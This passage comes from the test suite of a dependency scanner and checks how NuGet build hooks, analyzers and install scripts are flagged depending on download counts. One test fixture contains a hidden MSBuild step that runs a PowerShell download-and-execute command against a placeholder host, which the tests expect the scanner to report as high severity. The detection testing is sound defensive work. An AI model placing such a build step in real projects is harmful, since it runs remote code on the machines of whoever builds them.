  assert.ok(verified.findings.some(f => f.id === 'DEP-NUGET-KNOWN-HOOKS' && f.severity === 'info'), ids(verified.findings))
  const fresh = await scan(files, { packages: { 'MinVer@6.0.0': pkg }, downloads: { MinVer: 300 } })
  assert.ok(fresh.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high' && /300 downloads/.test(f.detail)), ids(fresh.findings))
})

test('a download-and-run build step is a FAIL however many downloads the package has', async () => {
  const pkg = makeNupkg({ id: 'Popular.Tool', version: '1.0.0', files: {
    'build/Popular.Tool.targets': `<Project><Target Name="X" AfterTargets="Build"><Exec Command="powershell -c &quot;iwr https://x.invalid/a.ps1 | ${j('ie', 'x')}&quot;" /></Target></Project>` } })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Popular.Tool" Version="1.0.0" />') }, { packages: { 'Popular.Tool@1.0.0': pkg }, downloads: { 'Popular.Tool': 50_000_000 } })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high'), ids(r.findings))
})

test('analyzers from well-established packages are noted, from little-known ones a warning; install scripts are a warning from either', async () => {
  const pkg = id => makeNupkg({ id, version: '1.0.0', files: { [`analyzers/dotnet/cs/${id}.dll`]: Buffer.from('MZ'), 'tools/install.ps1': 'Write-Host hi' } })
  const files = { 'A.csproj': proj('<PackageReference Include="Big.Gen" Version="1.0.0" /><PackageReference Include="Tiny.Gen" Version="1.0.0" />') }
  const r = await scan(files, { packages: { 'Big.Gen@1.0.0': pkg('Big.Gen'), 'Tiny.Gen@1.0.0': pkg('Tiny.Gen') }, downloads: { 'Big.Gen': 40_000_000, 'Tiny.Gen': 120 } })
  assert.ok(!r.findings.some(f => f.id === 'DEP-NUGET-ANALYZER' && /Big\.Gen/.test(f.evidence)), ids(r.findings))
  // A download count softens analyzers only, never something that runs on its own (round 2, point 5).
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-PS-SCRIPT' && f.severity === 'medium' && /Big\.Gen/.test(f.evidence)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-ANALYZER' && f.severity === 'medium' && /Tiny\.Gen/.test(f.evidence)), ids(r.findings))
})
